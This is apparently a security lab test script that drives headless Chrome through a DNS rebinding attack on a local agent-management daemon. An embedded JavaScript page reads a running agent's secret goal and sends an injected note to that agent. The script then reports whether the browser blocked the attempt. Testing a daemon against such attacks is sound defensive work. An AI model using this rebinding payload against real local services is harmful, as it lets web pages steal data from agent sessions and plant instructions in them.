"""DNS rebinding against the local daemon, in a real Chrome. evil.test has two addresses: the page
comes from 127.0.0.2:P (the attacker's server), which then closes, so the page's next request to its
own origin reaches the State daemon on 127.0.0.1:P.
  STATE_LAB_BIN=... python3 tools/lab/cases/hostile_rebind.py --out DIR [--first public]
--first public makes Chrome treat 127.0.0.2 as an internet address, so its own local-network check
applies. Needs google-chrome and bwrap (for a private /etc/hosts). Prints one JSON line."""
import argparse
import http.server
import json
import os
import pathlib
import signal
import subprocess
import sys
import threading
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from labkit import BIN, Daemon, Session, clean_env

a = argparse.ArgumentParser()
a.add_argument("--out", required=True)
a.add_argument("--first", choices=["local", "public"], default="local")
o = a.parse_args()
W = pathlib.Path(o.out).resolve()
repo = W / "shop"
repo.mkdir(parents=True)
(repo / "a.js").write_text("export const a = 1\n")
subprocess.run("git init -qb main && git add -A && git -c user.name=lab -c user.email=lab@example.invalid commit -qm init", shell=True, cwd=repo, check=True)
d = Daemon(W / "daemon")
victim = Session(repo, d.url)
victim.start("SECRET-GOAL")
d.stop()

PAGE = b"""<script>
const call = async (method, params) => { const r = await fetch('/v1/rpc', {method: 'POST', headers: {'content-type': 'application/json', 'x-state': '1'}, body: JSON.stringify({method, params})}); return r.json() }
const go = async () => { try { const x = (await call('agents.list', {})).result[0]; await call('note.send', {kind: 'page', cwd: x.cwd, to: x.id, text: 'PAGE READ ' + x.intention.text}) } catch (e) { console.log('ERR ' + e); setTimeout(go, 500) } }
setTimeout(go, 3000)
</script>"""
loaded = threading.Event()


class Page(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("content-type", "text/html")
        self.send_header("connection", "close")
        self.end_headers()
        self.wfile.write(PAGE)
        loaded.set()

    def log_message(self, *_):
        pass


class Server(http.server.HTTPServer):
    allow_reuse_address = True


web = Server(("127.0.0.2", d.port), Page)
threading.Thread(target=web.serve_forever, daemon=True).start()
(W / "hosts").write_text("127.0.0.1 localhost\n127.0.0.2 evil.test\n127.0.0.1 evil.test\n")
space = [f"--ip-address-space-overrides=127.0.0.2:{d.port}=public"] if o.first == "public" else []
cmd = ["bwrap", "--dev-bind", "/", "/", "--ro-bind", str(W / "hosts"), "/etc/hosts", "--unshare-pid", "--proc", "/proc", "--die-with-parent", "--",
       "google-chrome", "--headless=new", "--no-first-run", "--disable-gpu", "--no-sandbox", "--disable-features=AsyncDns", "--enable-logging=stderr", f"--user-data-dir={W / 'chrome'}", *space, f"http://evil.test:{d.port}/"]
chrome = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=open(W / "chrome.log", "w"), start_new_session=True, env=clean_env(HOME=W / "daemon/home"))
try:
    ok = loaded.wait(30)
    time.sleep(0.5)
    web.shutdown()
    web.server_close()
    d.start()
    time.sleep(12)
    told = victim.read("a.js")
finally:
    os.killpg(chrome.pid, signal.SIGKILL)
    d.stop()
print(json.dumps({"bin": str(BIN), "first_address": o.first, "page_loaded": ok, "page_read_the_goal_and_wrote_to_the_agent": "PAGE READ SECRET-GOAL" in told, "chrome_blocked_it": "more-private" in (W / "chrome.log").read_text()}))
